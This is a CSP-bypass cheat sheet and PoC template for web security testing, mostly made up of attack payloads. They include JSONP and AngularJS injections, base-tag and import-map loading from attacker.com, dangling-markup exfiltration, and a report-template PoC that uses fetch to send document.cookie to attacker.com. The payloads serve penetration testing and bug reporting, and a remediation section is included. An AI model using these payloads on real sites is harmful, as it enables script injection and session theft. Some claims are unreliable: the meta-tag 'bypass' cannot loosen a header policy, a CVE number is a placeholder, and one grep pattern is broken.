# CSP Bypass PoC Template

## Vulnerability Overview

**Vulnerability Type:** Content Security Policy Bypass  
**Severity:** High  
**CVSS 3.1 Score:** 7.5 (High)  
**CVSS Vector:** CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:U/C:H/I:H/A:H  
**CWE:** CWE-1021 (Improper Restriction of Rendered UI Layers or Frames)  

## Description

Content Security Policy (CSP) is designed to prevent XSS attacks by restricting which resources can be loaded and executed. However, misconfigurations or implementation flaws can allow attackers to bypass CSP restrictions and execute arbitrary JavaScript.

## Common CSP Bypass Vectors

### 1. JSONP Endpoint Bypass

**CSP Header:**
```http
Content-Security-Policy: script-src 'self' https://trusted-cdn.com
```

**Bypass Method:**
If `trusted-cdn.com` has a JSONP endpoint, it can be abused:

```html
<script src="https://trusted-cdn.com/jsonp?callback=alert(document.domain)"></script>
```

**PoC:**
```javascript
// Search for JSONP endpoints on whitelisted domains
https://trusted-cdn.com/api/search?callback=maliciousFunction
https://trusted-cdn.com/widget?jsonp=alert
```

### 2. AngularJS Bypass (ng-app)

**CSP Header:**
```http
Content-Security-Policy: script-src 'self'
```

**Bypass via AngularJS CDN:**
```html
<script src="https://ajax.googleapis.com/ajax/libs/angularjs/1.0.1/angular.js"></script>
<div ng-app>
  {{constructor.constructor('alert(1)')()}}
</div>
```

**Alternative AngularJS Payloads:**
```html
{{$on.constructor('alert(1)')()}}
{{toString.constructor.prototype.toString=toString.constructor.prototype.call;["a","alert(1)"].sort(toString.constructor)}}
```

### 3. Base Tag Injection

**CSP Header:**
```http
Content-Security-Policy: script-src 'self'
```

**Bypass:**
```html
<base href="https://attacker.com/">
<script src="/script.js"></script>
<!-- Loads from https://attacker.com/script.js -->
```

### 4. 'unsafe-eval' Exploitation

**CSP Header:**
```http
Content-Security-Policy: script-src 'self' 'unsafe-eval'
```

**Bypass:**
```html
<script>
eval(atob('YWxlcnQoZG9jdW1lbnQuZG9tYWluKQ=='));
</script>
```

```javascript
// Via setTimeout/setInterval
setTimeout('alert(1)', 100);
setInterval('alert(document.domain)', 1000);

// Via Function constructor
(new Function('alert(1)'))();
```

### 5. Nonce Reuse/Prediction

**CSP Header:**
```http
Content-Security-Policy: script-src 'nonce-abc123'
```

**Bypass if nonce is predictable or reused:**
```html
<script nonce="abc123">
alert(document.domain);
</script>
```

### 6. Path Traversal in 'self'

**CSP Header:**
```http
Content-Security-Policy: script-src 'self'
```

**Bypass via JSONP on same domain:**
```html
<script src="/api/jsonp?callback=alert(document.domain)"></script>
```

**Bypass via file upload:**
```javascript
// Upload malicious.js to /uploads/
<script src="/uploads/malicious.js"></script>
```

### 7. Wildcard Subdomain Bypass

**CSP Header:**
```http
Content-Security-Policy: script-src https://*.trusted.com
```

**Bypass:**
If you can control any subdomain:
```html
<script src="https://attacker-controlled.trusted.com/evil.js"></script>
```

Common subdomain takeover targets:
- GitHub Pages: `*.github.io`
- AWS S3: `*.s3.amazonaws.com`
- Azure: `*.azurewebsites.net`
- Heroku: `*.herokuapp.com`

### 8. Dangling Markup Injection

**CSP Header:**
```http
Content-Security-Policy: default-src 'self'; script-src 'nonce-random'
```

**Bypass (data exfiltration without script execution):**
```html
<img src='https://attacker.com/log?
<input type="hidden" name="csrf" value="
```

This captures everything until the next `"` and sends it to attacker.

### 9. Meta Tag Injection

**CSP Header:**
```http
Content-Security-Policy: script-src 'self'
```

**Bypass if you control early HTML:**
```html
<meta http-equiv="Content-Security-Policy" content="script-src *">
<script src="https://evil.com/payload.js"></script>
```

### 10. WebRTC/DNS Leak Bypass

**CSP Blocks JavaScript but allows connections:**
```html
<img src="https://attacker.com/log?data=SENSITIVE_INFO">
```

Even with strict CSP, data can be exfiltrated via:
- Image sources
- CSS `url()`
- `<link>` tags
- Form submissions

## Advanced CSP Bypass Techniques

### Chrome/Chromium-Specific Bypasses

#### 1. Sanitizer API Bypass (CVE-2023-XXXX)
```javascript
const dirty = '<img src=x onerror=alert(1)>';
const sanitizer = new Sanitizer();
element.setHTML(dirty, {sanitizer}); // May bypass CSP in some versions
```

#### 2. Trusted Types Bypass
```javascript
// If Trusted Types are misconfigured
const policy = trustedTypes.createPolicy('test', {
  createHTML: (input) => input
});
element.innerHTML = policy.createHTML('<img src=x onerror=alert(1)>');
```

### Firefox-Specific Bypasses

#### 1. Import Maps (Experimental)
```html
<script type="importmap">
{
  "imports": {
    "evil": "https://attacker.com/payload.js"
  }
}
</script>
<script type="module">
import 'evil';
</script>
```

### Safari-Specific Bypasses

#### 1. data: URI in certain contexts
```html
<iframe src="data:text/html,<script>alert(origin)</script>"></iframe>
```

## Step-by-Step Exploitation

### Phase 1: CSP Analysis

1. **Extract CSP Header**
   ```bash
   curl -I https://target.com | grep -i content-security-policy
   ```

2. **Parse CSP Directives**
   ```python
   import requests
   
   r = requests.get('https://target.com')
   csp = r.headers.get('Content-Security-Policy')
   print(csp)
   
   # Parse directives
   directives = {}
   for directive in csp.split(';'):
       parts = directive.strip().split()
       if parts:
           directives[parts[0]] = parts[1:]
   
   print("script-src:", directives.get('script-src'))
   ```

3. **Identify Weaknesses**
   ```javascript
   // Check for dangerous directives
   - 'unsafe-inline'
   - 'unsafe-eval'
   - Wildcard domains: *
   - data: URI allowed
   - Weak nonce implementation
   ```

### Phase 2: Bypass Discovery

4. **Test JSONP Endpoints**
   ```bash
   # Search for JSONP on whitelisted domains
   for domain in whitelisted_domains:
       curl "https://$domain/api?callback=test"
       curl "https://$domain/jsonp?jsonp=test"
   ```

5. **Check for AngularJS**
   ```bash
   curl https://target.com | grep -i angular
   # If found, test template injection
   ```

6. **Test File Upload**
   ```bash
   # Upload malicious.js
   # Try to load via <script src="/uploads/malicious.js">
   ```

### Phase 3: Exploitation

7. **Craft Payload**
   ```html
   <!-- JSONP bypass -->
   <script src="https://whitelisted-cdn.com/jsonp?callback=alert(document.domain)"></script>
   
   <!-- AngularJS bypass -->
   <div ng-app>{{constructor.constructor('alert(1)')()}}</div>
   
   <!-- Base tag bypass -->
   <base href="https://attacker.com/">
   <script src="/payload.js"></script>
   ```

8. **Verify Bypass**
   - Test in browser with CSP enabled
   - Confirm JavaScript execution
   - Verify data exfiltration

## Testing Tools

```bash
# CSP Evaluator (Google)
curl -X POST https://csp-evaluator.withgoogle.com/check \
  -d "csp=script-src 'self' https://cdn.example.com"

# CSP Auditor
npm install -g csp-auditor
csp-auditor https://target.com

# Burp CSP Auditor Extension
# Install from BApp Store

# Manual testing script
cat > test_csp.sh << 'EOF'
#!/bin/bash
URL=$1
CSP=$(curl -sI "$URL" | grep -i "content-security-policy:" | cut -d' ' -f2-)
echo "CSP: $CSP"

# Check for unsafe directives
echo "$CSP" | grep -E "unsafe-inline|unsafe-eval|data:|*" && echo "[!] Weak CSP found"
EOF
chmod +x test_csp.sh
./test_csp.sh https://target.com
```

## Remediation

### Strict CSP Configuration

```http
Content-Security-Policy: 
  default-src 'none';
  script-src 'nonce-{RANDOM}' 'strict-dynamic';
  style-src 'nonce-{RANDOM}';
  img-src 'self' https:;
  font-src 'self';
  connect-src 'self';
  base-uri 'none';
  frame-ancestors 'none';
  form-action 'self';
  require-trusted-types-for 'script';
```

### Best Practices

1. **Use Nonces Correctly**
   ```python
   import secrets
   
   def generate_nonce():
       return secrets.token_urlsafe(16)
   
   @app.route('/')
   def index():
       nonce = generate_nonce()
       response = render_template('index.html', nonce=nonce)
       response.headers['Content-Security-Policy'] = f"script-src 'nonce-{nonce}'"
       return response
   ```

2. **Avoid Whitelisting CDNs**
   - Host all scripts on your domain
   - Use Subresource Integrity (SRI)

3. **Enable Reporting**
   ```http
   Content-Security-Policy-Report-Only: default-src 'self'; report-uri /csp-report
   ```

4. **Use Trusted Types**
   ```javascript
   // Enforce Trusted Types
   Content-Security-Policy: require-trusted-types-for 'script'
   ```

## References

- **CSP Evaluator:** https://csp-evaluator.withgoogle.com/
- **CSP Bypass DB:** https://github.com/PortSwigger/csp-bypass
- **OWASP CSP:** https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html
- **CSP Level 3:** https://www.w3.org/TR/CSP3/

## Report Template

```markdown
**Title:** Content Security Policy Bypass via JSONP Endpoint

**Severity:** High (CVSS 7.5)

**CSP Configuration:**
```http
Content-Security-Policy: script-src 'self' https://cdn.trusted.com
```

**Description:**
The application's CSP whitelists https://cdn.trusted.com, which hosts a 
JSONP endpoint. This can be abused to execute arbitrary JavaScript despite CSP.

**Steps to Reproduce:**
1. Navigate to https://target.com/xss-vector
2. Inject payload: <script src="https://cdn.trusted.com/api?callback=alert(document.domain)"></script>
3. Observe CSP bypass and JavaScript execution

**Impact:**
- Bypasses XSS protection
- Session hijacking possible
- Cookie theft

**Proof of Concept:**
<script src="https://cdn.trusted.com/jsonp?callback=fetch('https://attacker.com/steal?c='+document.cookie)"></script>

**Remediation:**
1. Remove CDN from CSP whitelist
2. Use nonce-based CSP
3. Disable JSONP endpoints or validate callbacks
```

---

**Template Version:** 1.0  
**Last Updated:** 2025-01-XX  
**Author:** Glasseye Security Research
